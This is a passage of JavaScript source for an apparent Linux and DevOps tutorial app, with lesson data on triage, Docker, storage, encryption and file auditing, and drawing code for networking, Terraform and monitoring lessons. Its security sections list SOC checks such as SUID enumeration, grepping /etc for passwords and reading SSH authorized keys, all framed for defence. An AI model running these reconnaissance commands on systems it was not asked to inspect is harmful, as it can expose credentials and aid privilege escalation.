after changing SSH settings", "Config error or keys not set up.", "Keep the old session open while testing. Otherwise use the provider console."]]], ["audit", "Spotting suspicious activity", "Security", "firewall", "Know the quick checks a SOC analyst runs on a Linux host.", "First-look triage of a server you suspect is compromised.", [["Indicator of compromise", "Evidence such as an unknown user, process or connection."], ["Persistence", "How an attacker keeps access: cron, keys, services."], ["Lateral movement", "Using one host to reach others."], ["Evidence", "Do not overwrite logs. Copy them first."]], [["last -a | head", "Recent logins and where they came from."], ["sudo lastb | head", "Failed login attempts."], ["who -a", "Who is logged in now."], ["ps auxf", "Process tree. Look for odd parents and paths in /tmp."], ["ss -tunap", "Live connections with processes."], ["sudo grep -i \"accepted\" /var/log/auth.log | tail", "Successful SSH logins."], ["sudo find / -perm -4000 -type f 2>/dev/null", "SUID files that run as their owner."], ["sudo crontab -l; ls /etc/cron.*", "Look for unexpected scheduled jobs."], ["cat ~/.ssh/authorized_keys", "Are there keys you do not recognise?"]], [["Unknown outbound connection", "Possible malware or data exfiltration.", "Note the PID and path with ss -tunap, isolate the host and preserve logs before killing anything."]]], ["docker", "Docker host troubleshooting", "DevOps", "container", "Containers are Linux processes. The same tools help.", "Debugging containers that exit, run slow or cannot be reached.", [["Container", "An isolated process with its own filesystem."], ["Exit code 137", "Killed, often by the OOM killer."], ["Volume", "Storage that outlives a container."], ["Port mapping", "host:container, for example 8080:3000."]], [["docker ps -a", "All containers including stopped ones."], ["docker logs --tail 100 -f name", "Recent logs, following."], ["docker inspect name | less", "Full config, mounts and exit code."], ["docker exec -it name sh", "Open a shell inside."], ["docker stats", "Live CPU and memory per container."], ["docker system df", "Disk used by images and volumes."], ["docker system prune", "Remove stopped containers and unused images."]], [["Container exits at once", "The main process failed.", "docker logs name and docker inspect for the exit code."], ["Cannot reach the app on the host", "Port not published or app binds to 127.0.0.1.", "Use -p host:container and bind the app to 0.0.0.0."]]], ["script", "Bash scripting basics", "DevOps", "file", "Automate repeated steps with a short, safe script.", "Deploy helpers, backups and health checks.", [["Shebang", "#!/usr/bin/env bash on the first line."], ["set -euo pipefail", "Stop on errors and unset variables."], ["Variable", "NAME=value, read as $NAME."], ["Exit code", "Return 0 for success."]], [["chmod +x deploy.sh", "Make the script executable."], ["set -euo pipefail", "Put near the top for safer scripts."], ["if [ -f file ]; then echo ok; fi", "Test whether a file exists."], ["for f in *.log; do gzip \"$f\"; done", "Loop over files."], ["read -rsp \"Password: \" PW", "Read a secret without showing it. Never put secrets in the command."], ["bash -x script.sh", "Trace every line while it runs."], ["shellcheck script.sh", "Find mistakes before running."]], [["Script works in terminal, fails in cron", "Different PATH.", "Use absolute paths and set PATH at the top."], ["Spaces in names break the script", "Unquoted variables.", "Always quote: \"$var\"."]]],["paths", "Paths and navigation", "File system", "folder", "Absolute paths start at /. Relative paths start where you are. Shortcuts save typing.", "Moving around quickly, scripting without breaking on the working folder, and understanding hidden files.", [["Absolute path", "Starts with /, for example /etc/ssh/sshd_config."], ["Relative path", "Starts from the current folder, for example ../logs."], ["~ and . and ..", "Home folder, this folder, the parent folder."], ["Dotfile", "A name starting with . is hidden from plain ls."]], [["pwd", "Print the current folder."], ["cd /var/log", "Go to an absolute path."], ["cd -", "Return to the previous folder."], ["cd ~ or just cd", "Go to your home folder."], ["ls -a", "Show hidden files too."], ["realpath ../x", "Resolve a relative path and links to the full path."], ["basename /a/b/c.txt; dirname /a/b/c.txt", "Split a path into file name and folder."], ["pushd /etc; popd", "Jump to a folder and come back with a stack."]], [["No such file or directory", "A typo, wrong folder, or a broken symlink.", "Check with pwd and ls, and use Tab to complete names."], ["Script works only from one folder", "It uses relative paths.", "Use absolute paths or cd \"$(dirname \"$0\")\" at the top."]]], ["inspect", "Inspecting files: ls, stat, file", "File system", "file", "See size, owner, times and type before you change anything.", "Checking what a file really is, when it changed and who owns it.", [["Mode", "Type and permission bits, such as -rwxr-x---."], ["mtime / ctime / atime", "Content change, metadata change, last read."], ["Inode", "The record that stores a file's metadata."], ["Magic bytes", "The start of a file that tells file(1) its real type."]], [["ls -lah", "Long list with human sizes and hidden files."], ["ls -lt | head", "Newest files first."], ["stat file", "Size, inode, links, permissions and all three times."], ["file mystery.bin", "Guess the real type from the content, not the name."], ["head -n 20 file; tail -n 20 file", "First or last lines."], ["wc -l file", "Count lines."], ["sha256sum file", "Checksum to verify a download or detect change."], ["lsattr file", "Show special attributes such as immutable."]], [["File has no extension but you must know what it is", "Names are only labels.", "Run file name and head -c 64 name | xxd."], ["File looks unchanged but its time changed", "Metadata or a touch changed ctime or mtime.", "Compare with stat and sha256sum."]]], ["specialperm", "SUID, SGID, sticky bit and ACLs", "File system", "lock", "Three extra bits and ACLs handle cases that plain rwx cannot.", "Shared team folders, understanding why /tmp is safe, and spotting dangerous SUID files.", [["SUID (4000)", "A program runs as its owner, such as passwd running as root."], ["SGID (2000)", "On a folder, new files inherit the folder's group."], ["Sticky (1000)", "In a shared folder, only the owner can delete their files."], ["ACL", "Extra per-user or per-group rules on one file."]], [["ls -ld /tmp", "Shows drwxrwxrwt. The t is the sticky bit."], ["sudo chmod 2775 /srv/shared", "Group-writable folder where new files keep the group."], ["sudo chmod 1777 /srv/drop", "Everyone can write, only owners can delete."], ["find / -perm -4000 -type f 2>/dev/null", "List every SUID file. Review each one."], ["getfacl file", "Show ACL entries."], ["setfacl -m u:alice:rw file", "Give alice read and write without changing the group."], ["setfacl -x u:alice file", "Remove alice's entry."], ["setfacl -d -m g:devs:rwx /srv/app", "Default ACL so new files inherit it."]], [["Capital S or T in ls output", "The bit is set but execute is not.", "Add the execute bit, or remove the special bit if not needed."], ["New files get the wrong group", "The folder has no SGID.", "chmod g+s folder."], ["Unexpected SUID root binary", "A privilege escalation risk.", "Check the package owner with dpkg -S or rpm -qf, and remove the bit if unneeded."]]], ["links", "Inodes, hard and symbolic links", "File system", "file", "A file name points to an inode. Links add more names or shortcuts.", "Understanding why deleting does not always free space, and managing config shortcuts.", [["Inode", "Holds the data location and metadata, but not the name."], ["Hard link", "Another name for the same inode. Same filesystem only."], ["Symlink", "A small file holding a path, can cross filesystems and break."], ["Link count", "How many names point to an inode."]], [["ln file hard", "Create a hard link."], ["ln -s /etc/nginx/sites-available/app /etc/nginx/sites-enabled/app", "Create a symlink, the common nginx pattern."], ["ls -li", "Show inode numbers. Equal numbers are the same file."], ["readlink -f link", "Show where a symlink really leads."], ["find . -xtype l", "List broken symlinks."], ["stat -c %h file", "Show the link count."], ["df -i", "See inode use per filesystem."]], [["Symlink shows red or No such file", "The target moved or was deleted.", "Fix the target path or recreate the link."], ["Deleted a big file but space not freed", "Another hard link or an open process still uses it.", "Check ls -li, find -inum, and lsof +L1."], ["ln: failed to create hard link: Invalid cross-device link", "Hard links cannot cross filesystems.", "Use a symlink."]]], ["findfiles", "Finding files: find, locate, grep", "File system", "file", "find searches the live disk with filters. locate uses a prebuilt index.", "Hunting for configs, big files, recently changed files and leftovers.", [["find", "Walks folders and tests each file."], ["locate", "Fast lookup from an index updated by updatedb."], ["-exec", "Run a command on each match."], ["xargs", "Feed a list of names to a command."]], [["find /etc -name \"*.conf\" 2>/dev/null", "Find by name and hide permission errors."], ["find /var -type f -size +100M", "Files over 100 MB."], ["find /home -mtime -1", "Changed in the last day."], ["find /tmp -type f -mtime +7 -delete", "Delete files older than 7 days. Test without -delete first."], ["find . -user alice", "Files owned by alice."], ["find / -perm -o+w -type f 2>/dev/null", "World-writable files."], ["find . -name \"*.log\" -print0 | xargs -0 gzip", "Safe with spaces in names."], ["locate nginx.conf", "Instant search. Run sudo updatedb first."], ["grep -rIl \"password\" /etc 2>/dev/null", "Text files containing a word."]], [["find prints many Permission denied lines", "You cannot read some folders.", "Add 2>/dev/null or run with sudo."], ["locate misses a new file", "The index is old.", "sudo updatedb, or use find."], ["find -delete removed too much", "The test was too broad.", "Always run the same command with -print first."]]], ["mount", "Mounting and /etc/fstab", "File system", "disk", "A mount attaches a filesystem to a folder. fstab remounts it at boot.", "Attaching a data disk, an NFS share or a USB drive, and making it permanent.", [["Mount point", "The folder where a filesystem appears."], ["UUID", "A stable id for a filesystem, better than /dev/sdb1."], ["fstab", "The file listing what to mount at boot."], ["Mount options", "noexec, nosuid, nodev, ro and similar flags."]], [["lsblk -f", "Disks, partitions, filesystem type and UUID."], ["findmnt", "Tree of everything mounted."], ["sudo mount /dev/sdb1 /data", "Mount a partition."], ["sudo umount /data", "Unmount. Fails if the folder is busy."], ["sudo mount -a", "Mount everything in fstab. Use it to test an edit."], ["UUID=1234-abcd /data ext4 defaults,nofail 0 2", "A typical fstab line."], ["sudo blkid", "Show UUIDs and types."], ["lsof +f -- /data", "See what keeps a mount busy."]], [["Server will not boot after editing fstab", "A wrong line stops boot.", "Use nofail, test with mount -a, and fix from rescue mode if needed."], ["umount: target is busy", "A process has files open or a shell is inside.", "Find it with lsof or fuser -vm /data, then cd out or stop it."], ["Mount vanished after reboot", "It was never added to fstab.", "Add a UUID line and run mount -a."]]], ["fstypes", "Filesystem types: ext4, xfs, btrfs", "File system", "server", "The filesystem decides how data is laid out, grown, repaired and protected.", "Picking a format for a new disk and knowing what each can and cannot do.", [["ext4", "The default on many distros. Reliable and well understood. Can grow and shrink offline."], ["xfs", "Strong with large files and parallel I/O. Grows online, cannot shrink."], ["btrfs / ZFS", "Snapshots, checksums and built-in volume features."], ["Journal", "A log that makes crash recovery fast."]], [["lsblk -f", "See the type of each filesystem."], ["sudo mkfs.ext4 /dev/sdb1", "Format as ext4. This erases the partition."], ["sudo mkfs.xfs /dev/sdb1", "Format as xfs."], ["sudo resize2fs /dev/sdb1", "Grow ext4 to fill its partition."], ["sudo xfs_growfs /data", "Grow a mounted xfs."], ["sudo tune2fs -l /dev/sdb1 | head", "Show ext4 settings such as reserved blocks."], ["df -T", "Filesystem type next to usage."]], [["mkfs formatted the wrong disk", "The device name was wrong.", "Always confirm with lsblk and blkid first. Data on that disk is gone, so restore from backup."], ["Cannot shrink xfs", "xfs does not support shrinking.", "Back up, recreate smaller and restore."]]], ["parts", "Disks and partitions", "File system", "disk", "A disk is split into partitions. Each partition gets a filesystem.", "Adding storage to a server or a cloud volume safely.", [["Block device", "A disk or partition such as /dev/sdb or /dev/nvme0n1."], ["Partition table", "GPT on modern systems, MBR on old ones."], ["Partition", "A slice of the disk, such as /dev/sdb1."], ["Device name", "Can change between boots. Prefer UUIDs."]], [["lsblk", "Disks and partitions as a tree."], ["sudo fdisk -l", "Partition tables for all disks."], ["sudo parted /dev/sdb --script mklabel gpt mkpart data ext4 0% 100%", "Create a GPT table and one partition."], ["sudo partprobe /dev/sdb", "Tell the kernel about the new table."], ["sudo mkfs.ext4 /dev/sdb1", "Create the filesystem."], ["sudo growpart /dev/xvda 1", "Grow a partition after enlarging a cloud volume."]], [["New cloud disk is not visible", "It is attached but has no partition or mount.", "Check lsblk, then partition, format and mount."], ["Volume enlarged in AWS but df unchanged", "The partition and filesystem were not grown.", "growpart then resize2fs or xfs_growfs."]]], ["lvm", "LVM: grow storage online", "File system", "disk", "LVM stacks flexible volumes on top of disks so you can resize without repartitioning.", "Growing /var or /data when it fills, without downtime.", [["PV", "Physical volume, a disk given to LVM."], ["VG", "Volume group, a pool made of PVs."], ["LV", "Logical volume, a slice of the pool that holds a filesystem."], ["Extent", "The small unit LVM allocates in."]], [["sudo pvs; sudo vgs; sudo lvs", "Short summaries of each layer."], ["sudo pvcreate /dev/sdc", "Give a new disk to LVM."], ["sudo vgextend vg0 /dev/sdc", "Add it to the pool."], ["sudo lvextend -r -L +20G /dev/vg0/data", "Grow the volume by 20 GB and resize its filesystem (-r)."], ["sudo lvcreate -L 10G -n logs vg0", "Create a new 10 GB volume."], ["sudo lvcreate -s -L 2G -n snap /dev/vg0/data", "Take a snapshot."]], [["lvextend worked but df is the same", "The filesystem was not resized.", "Use -r, or run resize2fs or xfs_growfs."], ["No free extents in the volume group", "The pool is used up.", "Add a disk with pvcreate and vgextend."]]], ["fsck", "Repair and recovery", "File system", "shield", "After a crash or disk error, check the filesystem offline and recover what you can.", "A server that boots into read-only mode or emergency mode.", [["fsck", "Checks and repairs a filesystem. Run it on an unmounted device."], ["Read-only remount", "The kernel protects data after an I/O error."], ["lost+found", "Where orphaned fragments end up after repair."], ["SMART", "Health data reported by the drive."]], [["dmesg -T | grep -i \"i/o error\\|ext4\\|xfs\"", "Look for disk and filesystem errors."], ["sudo umount /data && sudo fsck -f /dev/sdb1", "Check an ext4 volume."], ["sudo xfs_repair /dev/sdb1", "Repair xfs when unmounted."], ["sudo smartctl -a /dev/sda", "Drive health report (smartmontools)."], ["sudo mount -o remount,rw /", "Try to make a read-only root writable again."], ["sudo ddrescue /dev/sdb /backup/sdb.img map.log", "Copy a failing disk before repair."], ["sudo testdisk", "Recover deleted partitions."]], [["System mounted read-only", "I/O errors triggered protection.", "Check dmesg, back up, then fsck from rescue mode."], ["fsck on a mounted filesystem", "Risk of damage.", "Unmount first or boot rescue media."], ["Disk shows many reallocated sectors", "The drive is failing.", "Replace it and restore from backup. Do not keep writing to it."]]], ["archive", "Archives and backups: tar, rsync", "File system", "pkg", "tar bundles files. rsync copies only what changed. Together they cover most backups.", "Nightly backups, migrating a folder and keeping permissions intact.", [["tar", "Packs many files into one archive and can compress it."], ["rsync", "Syncs two places, sending only differences."], ["Snapshot", "A point-in-time copy, often from LVM or btrfs."], ["3-2-1 rule", "Three copies, two media, one off-site."]], [["tar -czf backup.tar.gz /etc /home/athul", "Create a compressed archive."], ["tar -tzf backup.tar.gz | head", "List the contents without extracting."], ["tar -xzf backup.tar.gz -C /restore", "Extract into a chosen folder."], ["rsync -aHAX --delete /data/ /backup/data/", "Mirror a folder and keep permissions, links and ACLs."], ["rsync -avz -e ssh /data/ user@host:/backup/", "Sync to another server over SSH."], ["rsync -avn /data/ /backup/data/", "Dry run. See what would change."], ["sha256sum backup.tar.gz", "Record a checksum to verify later."]], [["Restore loses owners and permissions", "Not run as root or without -p.", "Extract as root with tar -xpf, and use rsync -a."], ["rsync deleted files on the destination", "The --delete flag was used with a wrong path.", "Always dry-run with -n, and mind the trailing slash."], ["Backup you never tested", "It may be corrupt or incomplete.", "Do a test restore on a schedule."]]], ["attrs", "Attributes, quotas and limits", "File system", "lock", "Extra controls stop deletion, cap space per user and protect important files.", "Protecting a config from accidental or malicious edits, and sharing a disk fairly.", [["Immutable (+i)", "Nobody can change, delete or link the file, even root."], ["Append-only (+a)", "Data can be added but not rewritten, good for logs."], ["Quota", "A limit on space or file count for a user or group."], ["Reserved blocks", "Space ext4 keeps for root, usually 5%."]], [["sudo chattr +i /etc/resolv.conf", "Make a file immutable."], ["sudo chattr -i /etc/resolv.conf", "Allow changes again."], ["lsattr /etc/resolv.conf", "Show attributes."], ["sudo chattr +a /var/log/app.log", "Allow appends only."], ["sudo quota -u alice", "Show a user's quota."], ["sudo repquota -a", "Report quota use on all filesystems."], ["sudo tune2fs -m 1 /dev/sdb1", "Reserve 1 percent for root instead of 5."]], [["Operation not permitted even as root", "The immutable flag is set.", "lsattr, then chattr -i, make the change, and set it again if needed."], ["Disk quota exceeded", "The user hit a limit.", "Clean up or raise the quota with edquota."]]], ["virtual", "/proc, /sys, /dev and tmpfs", "File system", "gear", "Some paths are not on disk. They are windows into the kernel and memory.", "Reading live system data and understanding why /dev and /proc files have no size.", [["/proc", "Process and kernel information as files."], ["/sys", "Devices and drivers, and settings you can tune."], ["/dev", "Device files such as disks, terminals and /dev/null."], ["tmpfs", "A filesystem in RAM, such as /run and often /tmp."]], [["cat /proc/cpuinfo | head", "CPU details."], ["cat /proc/meminfo | head", "Memory counters used by free."], ["ls /proc/1234/fd", "Open files of process 1234."], ["cat /proc/mounts", "The kernel's view of mounts."], ["ls -l /dev/sd* /dev/null", "See device files."], ["df -h /run /dev/shm", "tmpfs usage."], ["sysctl vm.swappiness", "Read a kernel setting backed by /proc/sys."], ["sudo sysctl -w vm.swappiness=10", "Change it until reboot."]], [["Files in /proc show size 0", "They are generated on read.", "This is normal. Use cat to read them."], ["/dev/shm or /run is full", "tmpfs lives in RAM.", "Find the large files with du and delete them."]]], ["luks", "Encrypting disks with LUKS", "File system", "key", "LUKS encrypts a whole partition so a stolen disk is unreadable.", "Protecting laptops and data volumes, and meeting compliance rules.", [["LUKS", "The standard Linux disk encryption format."], ["Passphrase / key slot", "What unlocks the volume. You can have several."], ["Mapper device", "The decrypted view at /dev/mapper/name."], ["Header", "The metadata block. Back it up."]], [["sudo cryptsetup luksFormat /dev/sdb1", "Encrypt the partition. This erases it and prompts for a passphrase."], ["sudo cryptsetup open /dev/sdb1 secure", "Unlock it as /dev/mapper/secure."], ["sudo mkfs.ext4 /dev/mapper/secure", "Create a filesystem inside."], ["sudo mount /dev/mapper/secure /secure", "Mount the decrypted volume."], ["sudo umount /secure && sudo cryptsetup close secure", "Lock it again."], ["sudo cryptsetup luksHeaderBackup /dev/sdb1 --header-backup-file hdr.img", "Back up the header and store it safely."]], [["Forgot the passphrase", "The data cannot be recovered.", "Use another key slot if you added one. Otherwise restore from backup."], ["Header damaged", "The volume cannot unlock.", "Restore the header backup."]]], ["fsperf", "Filesystem performance and I/O", "File system", "clock", "Slow disks make everything slow. Measure before tuning.", "Finding which disk is busy and which process is hammering it.", [["IOPS", "Operations per second a disk can handle."], ["Throughput", "Megabytes per second."], ["Latency", "Time for one request. High latency feels like a hang."], ["Page cache", "Free RAM used to speed up reads."]], [["iostat -x 1 3", "Per-disk utilisation and wait time."], ["sudo iotop -o", "Processes doing I/O right now."], ["vmstat 1 5", "Watch the wa (iowait) column."], ["df -h; df -i", "Rule out full disks and inodes."], ["dd if=/dev/zero of=test bs=1M count=512 oflag=direct", "Rough write speed. Delete the test file afterwards."], ["mount | grep noatime", "Check if noatime is used to avoid read writes."], ["free -h", "See cache, which is not wasted memory."]], [["High iowait, idle CPU", "The disk or network mount is the bottleneck.", "Use iotop and iostat to find the process and the device."], ["Everything slows during backups", "Backup competes for I/O.", "Run it with ionice -c3 nice -n 19 or off-peak."]]], ["fsaudit", "Security: watching file changes", "File system", "firewall", "Know which files changed, who changed them and which ones are risky.", "SOC triage, integrity checks and finding dangerous permissions.", [["Integrity check", "Compare files against a known good baseline."], ["auditd", "Kernel auditing that logs file access by rule."], ["inotify", "Kernel events when a file changes."], ["World-writable", "Anyone can modify it. Usually a mistake."]], [["sudo find / -xdev -mtime -1 -type f 2>/dev/null | head", "Files changed in the last day."], ["sudo find / -xdev -perm -0002 -type f 2>/dev/null", "World-writable files."], ["sudo find / -xdev -nouser -o -nogroup 2>/dev/null", "Files with no valid owner."], ["sudo auditctl -w /etc/passwd -p wa -k passwd_watch", "Log writes to /etc/passwd."], ["sudo ausearch -k passwd_watch", "Read those events."], ["sudo debsums -c", "Show changed package files on Debian or Ubuntu."], ["sudo rpm -Va", "Verify packages on RHEL family."], ["sudo aide --check", "Compare against an AIDE baseline."]], [["Unexpected file in /tmp or /dev/shm", "Possible malware staging.", "Copy it for evidence, check the process using it with lsof, then isolate the host."], ["Config changed with no record", "No auditing was enabled.", "Add auditd rules or a file integrity tool going forward."]]]];
var LNXCATS=['Basics','File system','Processes and services','Networking','Troubleshooting','Security','DevOps'];
var lnxSeen=lsGet('lnxseen',[]);
function lnxById(id){for(var i=0;i<LNX.length;i++)if(LNX[i][0]===id)return LNX[i];return null}

/* ---------- contents window: sidebar of sections, list of everything inside ---------- */

/* ---------- Networking lesson ---------- */
var NETM=[['DNS lookup','UDP 53','no','0'],['TCP handshake','TCP 443','no','1.5'],['HTTP request','TCP 80','no','2'],['TLS encryption','TCP 443','yes','3'],['Firewall rule','TCP 22','yes','3'],['Full trip','TCP 443','yes','3']];
function netMetrics(s){var m=NETM[s.k];return [['Stage',m[0],'ok'],['Port',m[1],s.k===4?'bad':'ok'],['Encrypted',m[2],m[2]==='yes'?'ok':'warn'],['Round trips',m[3],'ok']]}
function drawNet(s){
  IOY=70;var o='',q=Qnew(),k=s.k;
  var cp=P(1.7,8.4,0),sp=P(10.1,8.4,0),dp=P(5.1,3.4,0);
  Qadd(q,0,4,plat(0,4,3.4,3.4,'idle')+'<g>'+ic('user',P(1,4.8,5)[0]-22,P(1,4.8,5)[1]-60,44)+'</g>');
  o+=T(cp[0],cp[1]+4,'your browser','lbl xs','middle');
  Qadd(q,4,0,plat(4,0,2.2,2.2,k===0?'run':'idle')+bill('cloud',5.1,1.1,6,50));
  o+=T(dp[0],dp[1]+4,'DNS server','lbl xs','middle');
  Qadd(q,8.4,4,plat(8.4,4,3.4,3.4,k===4?'bad':'ok')+rack(9.1,4.6,k===4?'hot':'ok'));
  o+=T(sp[0],sp[1]+4,'web server','lbl xs','middle');
  var A=[[3.4,5.7],[8.4,5.7]],Ar=[[8.4,5.7],[3.4,5.7]],D=[[1.7,4],[1.7,1.1],[4,1.1]],Dr=[[4,1.1],[1.7,1.1],[1.7,4]];
  o+=pipe(A,k>=1&&k!==4?'flow':null)+pipe(D,k===0?'flow':null);
  if(k===0){o+=packet(pipeD(D),2,0,'c-req')+packet(pipeD(Dr),2,1,'c-res')+chip(dp[0]+40,dp[1]-110,'shop.example.com → 203.0.113.7')}
  if(k===1){o+=packet(pipeD(A),1.6,0,'c-req')+packet(pipeD(Ar),1.6,.5,'c-res')+packet(pipeD(A),1.6,1,'c-req');o+=chip(330,30,'SYN → SYN-ACK → ACK')}
  if(k===2){o+=packet(pipeD(A),2,0,'c-req')+packet(pipeD(Ar),2,1,'c-res');o+=chip(330,30,'GET /index.html → 200 OK')}
  if(k===3||k===5){o+=packet(pipeD(A),2,0,'c-req')+packet(pipeD(Ar),2,1,'c-res');o+=chip(330,30,k===5?'DNS → TCP → TLS → HTTP':'certificate checked, keys agreed')}
  if(k===4){o+=pipe(A,'dead')+chip(330,30,'port 22 blocked, 443 open','c-bad');var fp=P(7.2,5.7,22);o+=chip(fp[0],fp[1]-20,'firewall','c-bad')+packet(pipeD([[3.4,5.7],[7.2,5.7]]),2,0,'c-slow')}
  return o+Qflush(q);
}
LESSONS.push({
  id:'network',icon:'cloud',parts:[["user", {}, "Browser", "The client that starts every request."], ["cloud", {}, "DNS", "Turns a name into an IP address."], ["server", {}, "Server", "Answers on a port, such as 443."], ["firewall", {}, "Firewall", "Allows or blocks traffic by port."]],name:'Networking',
  blurb:'Follow one web request from the browser: name lookup, connection, encryption, the HTTP exchange and the firewall rules that decide what gets through.',
  legend:[['c-req','request'],['c-res','response'],['c-slow','blocked'],['c-bad','denied']],
  draw:drawNet,metrics:netMetrics,
  steps:[
   {label:'DNS',tag:'NAME',title:'First, turn the name into an address',
    text:'Computers route by IP address, not by name. Your browser asks a DNS server where shop.example.com lives and gets back an IP such as 203.0.113.7. The answer is cached so the next lookup is instant.',
    idea:'DNS is a phone book. If DNS fails, the site looks down even though the server is fine.',scene:{k:0}},
   {label:'TCP',tag:'CONNECT',title:'Then open a connection',
    text:'TCP sets up a reliable connection with three messages: SYN, SYN-ACK, ACK. Only after that handshake can data flow. Each round trip costs real time, which is why distance matters.',
    idea:'A port picks the service on the machine. 80 is HTTP, 443 is HTTPS, 22 is SSH.',scene:{k:1}},
   {label:'HTTP',tag:'REQUEST',title:'Send the HTTP request',
    text:'The browser sends a request such as GET /index.html. The server answers with a status code and the content. 200 means OK, 404 not found, 500 a server error.',
    idea:'HTTP is plain text on its own. Anyone on the path could read it.',scene:{k:2}},
   {label:'TLS',tag:'SECURE',title:'TLS encrypts the conversation',
    text:'HTTPS wraps HTTP in TLS. The server proves who it is with a certificate, both sides agree on keys, and everything after that is encrypted. That is the padlock in the address bar.',
    idea:'A certificate proves identity. Encryption keeps the contents private.',scene:{k:3}},
   {label:'Firewall',tag:'BLOCK',title:'Firewalls allow or deny by port',
    text:'A firewall or cloud security group lists which ports and sources are allowed. Open 443 to the world, but keep 22 (SSH) limited to your own IP. Anything not allowed is dropped silently, which looks like a timeout.',
    idea:'Default deny. Open only the ports you need, to the sources that need them.',scene:{k:4}},
   {label:'Whole trip',tag:'RECAP',title:'The whole trip, end to end',
    text:'DNS finds the address, TCP opens the connection, TLS secures it, HTTP carries the request and response, and the firewall allowed it all on port 443. When something breaks, check these layers in order.',
    idea:'Debug in order: DNS, connection, firewall, TLS, then the application.',scene:{k:5}}
  ]
});

/* ---------- Terraform lesson ---------- */
function tfMetrics(s){var m=[['write','0','0','0'],['init','0','0','0'],['plan','3','0','0'],['apply','3','0','0'],['change','1','1','0'],['destroy','0','0','3']][s.k];return [['Command',['write','init','plan','apply','apply','destroy'][s.k],'ok'],['To add',m[1],'ok'],['To change',m[2],s.k===4?'warn':'ok'],['To destroy',m[3],s.k===5?'bad':'ok']]}
function drawTF(s){
  IOY=70;var o='',q=Qnew(),k=s.k,cp=P(1.7,8.4,0),rp=P(9.6,8.4,0),i;
  Qadd(q,0,4,plat(0,4,3.4,3.4,k<3?'run':'idle')+vpanel(0.3,4.5,6,2.6,36,'x','list'));
  o+=T(cp[0],cp[1]+4,'main.tf','lbl xs','middle');
  Qadd(q,8,3.6,plat(8,3.6,3.6,4,k>=3&&k<5?'ok':'idle'));
  var n=k>=3&&k<5?3:0;
  var kinds=['rack','cloud','disk'];
  var RN=[['web server','server'],['logs bucket','bucket'],['network','cloud']];
  for(i=0;i<n;i++){var y=3.9+i*1.2;Qadd(q,8.4,y,ibox(8.5,y,5,2.6,0.9,12,i===1&&k===4?'amber':'teal',{glow:'rgba(255,138,31,.45)'})+bill(RN[i][1],9.6,y+0.45,22,26));var lq=P(11.2,y+0.45,10);o+=leader(lq[0]+16,lq[1],lq[0]+30,lq[1],'#ff8a1f')+T(lq[0]+34,lq[1]+4,RN[i][0]+(i===1&&k===4?' ~':' +'),'lbl sm')}
  if(k>=3&&k<5)o+=chip(cp[0]+30,cp[1]+36,'state saved','c-res');
  if(k===2)for(i=0;i<3;i++){var y2=3.9+i*1.2;Qadd(q,8.4,y2,ibox(8.5,y2,5,2.6,0.9,12,'grey',{op:.45}))}
  if(k===5)o+=chip(rp[0]-60,rp[1]-130,'3 resources removed','c-bad');
  o+=T(rp[0]-60,rp[1]+4,'cloud account','lbl xs','middle');
  var A=[[3.4,5.7],[8,5.7]];o+=pipe(A,k>=2&&k<=4?'flow':(k===5?'dead':null));
  if(k===2||k===3)o+=packet(pipeD(A),2,0,'c-req');
  var tx=['Terraform reads .tf files','terraform init downloads the provider','Plan: 3 to add, 0 to change, 0 to destroy','Apply complete! 3 added','Plan: 0 to add, 1 to change','Destroy complete! 3 destroyed'];
  o+=chip(330,30,tx[k]);
  return Qflush(q)+o;
}
LESSONS.push({
  id:'terraform',icon:'gear',parts:[["file", {"t": "doc"}, "Config", "Files that describe the infrastructure you want."], ["gear", {}, "Provider", "The plugin that talks to a cloud API."], ["clipboard", {}, "Plan", "A preview of what will change."], ["cloud", {}, "State", "Terraform's record of what it created."]],name:'Terraform',
  blurb:'Describe infrastructure in code, preview the changes and apply them. See init, plan, apply, drift and destroy with a small cloud account.',
  legend:[['c-req','api call'],['c-res','response'],['c-bad','removed']],
  draw:drawTF,metrics:tfMetrics,
  steps:[
   {label:'Write',tag:'CODE',title:'Describe what you want',text:'In Terraform you write what the end result should be: three resources, say a server, a bucket and a network. You do not write the steps to create them. The files are plain text, so they live in Git like any code.',idea:'Declarative means you state the goal and the tool works out the steps.',scene:{k:0}},
   {label:'Init',tag:'SETUP',title:'terraform init downloads providers',text:'A provider is a plugin that knows one platform, such as AWS. init downloads the providers your config needs and prepares the working folder. You run it once per project and again when providers change.',idea:'No provider, no way to talk to the cloud.',scene:{k:1}},
   {label:'Plan',tag:'PREVIEW',title:'terraform plan shows the change first',text:'Plan compares your files with the state and the real cloud, then lists what it would add, change or destroy. Nothing is touched yet. Read the plan like a code review.',idea:'Always read the plan. The destroy count is the number to watch.',scene:{k:2}},
   {label:'Apply',tag:'BUILD',title:'terraform apply makes it real',text:'Apply runs the plan. Terraform calls the cloud API, creates the three resources and records them in the state file. Resources that do not depend on each other are created in parallel.',idea:'State maps your code to real resources. Protect it and store it remotely for teams.',scene:{k:3}},
   {label:'Change',tag:'UPDATE',title:'Edit the code, plan again',text:'Change one setting in the file and run plan again. Terraform shows only the difference: one resource to change, the others untouched. If someone edited the cloud by hand, plan also reveals that drift.',idea:'Fix drift by changing the code, not the console.',scene:{k:4}},
   {label:'Destroy',tag:'CLEAN UP',title:'terraform destroy removes everything',text:'Destroy deletes every resource tracked in the state. It is perfect for lab environments you do not want to keep paying for, and dangerous in production.',idea:'Use workspaces or separate state so a lab destroy can never touch production.',scene:{k:5}}
  ]
});

/* ---------- Monitoring lesson ---------- */
function monMetrics(s){var v=[['Error rate','0.2%','ok'],['Error rate','0.2%','ok'],['Error rate','6%','bad'],['Error rate','6%','bad'],['Error rate','0.3%','ok']][s.k];return [v,['Latency p95',s.k>=2&&s.k<4?'2.4 s':'180 ms',s.k>=2&&s.k<4?'bad':'ok'],['Alert',s.k===2||s.k===3?'firing':'quiet',s.k===2||s.k===3?'bad':'ok'],['Logs / min',s.k>=1?'1.2k':'0','ok']]}
function drawMon(s){
  IOY=70;var o='',q=Qnew(),k=s.k,ap=P(1.7,8.4,0),mp=P(5.1,3.4,0),op=P(9.8,8.4,0),bad=k===2||k===3;
  Qadd(q,0,4,plat(0,4,3.4,3.4,bad?'bad':'ok')+rack(0.7,4.6,bad?'hot':'ok'));
  o+=T(ap[0],ap[1]+4,'your app','lbl xs','middle');
  Qadd(q,4,0,plat(4,0,2.6,2.2,'run')+vpanel(4.2,0.4,6,2.1,40,'x','dash'));
  o+=T(mp[0],mp[1]+4,'dashboards','lbl xs','middle');
  Qadd(q,8.4,4,plat(8.4,4,3.4,3.4,bad?'wait':'idle')+bill('firewall',9.6,5.2,8,44));
